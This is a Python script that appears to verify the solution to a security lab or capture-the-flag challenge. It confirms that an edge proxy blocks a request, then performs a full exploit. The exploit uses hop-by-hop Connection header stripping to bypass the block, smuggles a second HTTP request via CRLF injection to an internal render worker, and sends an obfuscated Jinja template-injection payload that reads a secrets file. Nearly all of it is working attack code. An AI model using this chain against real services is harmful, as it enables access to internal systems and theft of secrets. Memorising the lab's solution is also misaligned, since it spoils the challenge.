import http.client
import json
import os
import urllib.error
import urllib.parse
import urllib.request


def verify() -> None:
    proxy_url = os.environ.get("EH_PROXY_URL", "http://127.0.0.1:8080")
    lab_host = os.environ.get("EH_LAB_HOST", "hop-desync.labs.localhost")

    # Confirm edge restriction fires cleanly without Connection bypass
    blocked_req = urllib.request.Request(
        f"{proxy_url}/api/v1/render/preview",
        data=json.dumps({"theme": "nord"}).encode("utf-8"),
        headers={"Host": lab_host, "Content-Type": "application/json"},
        method="POST",
    )
    try:
        urllib.request.urlopen(blocked_req, timeout=5)
        raise AssertionError("Expected 403 without hop-by-hop header strip")
    except urllib.error.HTTPError as he:
        assert he.code == 403

    jinja_tpl = "{% set g = lipsum|attr('_'~'_globals_'~'_') %}{% set b = g['_'~'_builtins_'~'_'] %}{% print(b['op'~'en']('/run/secrets/eh_flag').read()) %}"
    smuggled_body = json.dumps({"tpl": jinja_tpl})
    smuggled_theme = (
        "nord HTTP/1.1\r\n"
        "Host: render-worker:9000\r\n"
        "Connection: keep-alive\r\n"
        "\r\n"
        "POST /internal/compile HTTP/1.1\r\n"
        "Host: render-worker:9000\r\n"
        "Content-Type: application/json\r\n"
        f"Content-Length: {len(smuggled_body)}\r\n"
        "Connection: close\r\n"
        "\r\n"
        f"{smuggled_body}\r\n"
        "GET /ignored"
    )

    u = urllib.parse.urlparse(proxy_url)
    conn = http.client.HTTPConnection(u.hostname or "127.0.0.1", u.port or 80, timeout=6)
    try:
        conn.request(
            "POST",
            "/api/v1/render/preview",
            body=json.dumps({"theme": smuggled_theme}).encode("utf-8"),
            headers={
                "Host": lab_host,
                "Content-Type": "application/json",
                "Connection": "close, X-Edge-Blocked",
            },
        )
        resp = conn.getresponse()
        raw = resp.read().decode("utf-8")
        assert resp.status == 200, (resp.status, raw)
        data = json.loads(raw)
        assert "EH{" in data["workerWireResponse"]
    finally:
        conn.close()


if __name__ == "__main__":
    verify()
